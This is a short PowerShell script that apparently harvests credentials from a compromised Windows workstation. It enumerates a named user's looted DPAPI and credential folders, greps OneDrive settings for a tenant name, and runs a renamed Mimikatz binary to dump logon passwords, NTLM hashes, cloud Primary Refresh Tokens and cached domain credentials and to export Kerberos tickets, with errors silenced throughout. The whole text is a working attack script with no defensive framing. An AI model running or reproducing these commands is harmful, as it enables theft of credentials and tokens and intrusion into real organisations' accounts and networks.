$ErrorActionPreference='SilentlyContinue'
$L='C:\Temp\loot\ws02'; $M="$L\mimi"; New-Item -ItemType Directory -Force $M|Out-Null
"=== PROTECTDIR"; Get-ChildItem "$L\C__Users_a.berg_AppData_Roaming_Microsoft_Protect_S-1-5-21-2125119760-3374649821-188723107-1114" -Force | % { "$($_.Length)|$($_.Name)" }
"=== CRED1"; Get-ChildItem "$L\C__Users_a.berg_AppData_Roaming_Microsoft_Credentials" -Force | % { $_.Name }
"=== CRED2"; Get-ChildItem "$L\C__Users_a.berg_AppData_Local_Microsoft_Credentials" -Force | % { $_.Name }
"=== ODGREP"; Get-ChildItem "$L\OneDriveLocal" -Recurse -File -Include *.ini,*.json,*.cfg,*.dat -EA 0 | Select-String -Pattern 'mizanchain|onmicrosoft' -List | % { $_.Path.Replace($L,'') + ' :: ' + $_.Line.Trim() } | Select -First 30
"=== ODSET"; Get-ChildItem "$L\C__Users_a.berg_AppData_Local_Microsoft_OneDrive_settings" -Recurse -File | % { "$($_.Length)|$($_.FullName.Replace($L,''))" } | Select -First 40
& C:\Temp\mk.exe "privilege::debug" "sekurlsa::logonpasswords" "exit" 2>&1 | Out-File -Encoding utf8 "$M\logon.txt"
& C:\Temp\mk.exe "privilege::debug" "sekurlsa::cloudap" "exit" 2>&1 | Out-File -Encoding utf8 "$M\cloudap.txt"
& C:\Temp\mk.exe "privilege::debug" "lsadump::cache" "exit" 2>&1 | Out-File -Encoding utf8 "$M\cache.txt"
& C:\Temp\mk.exe "privilege::debug" "sekurlsa::tickets /export" "exit" 2>&1 | Out-File -Encoding utf8 "$M\tickets.txt"
"=== LOGON"; (Get-Content "$M\logon.txt" | Select-String 'Authentication Id|User Name|Domain|NTLM|Password|SHA1|DPAPI') | % { $_.Line } | Select -First 90
"=== CLOUDAP"; (Get-Content "$M\cloudap.txt" | Select-String 'User Name|Domain|PRT|Key|Azure|Certificate|NU') | % { $_.Line } | Select -First 40
"=== CACHE"; (Get-Content "$M\cache.txt" | Select-String 'mscache|Domain|User') | % { $_.Line } | Select -First 40
"=== TICKETS"; Get-ChildItem C:\Temp -Filter '*.kirbi' -EA 0 | % { "$($_.Length)|$($_.Name)" }
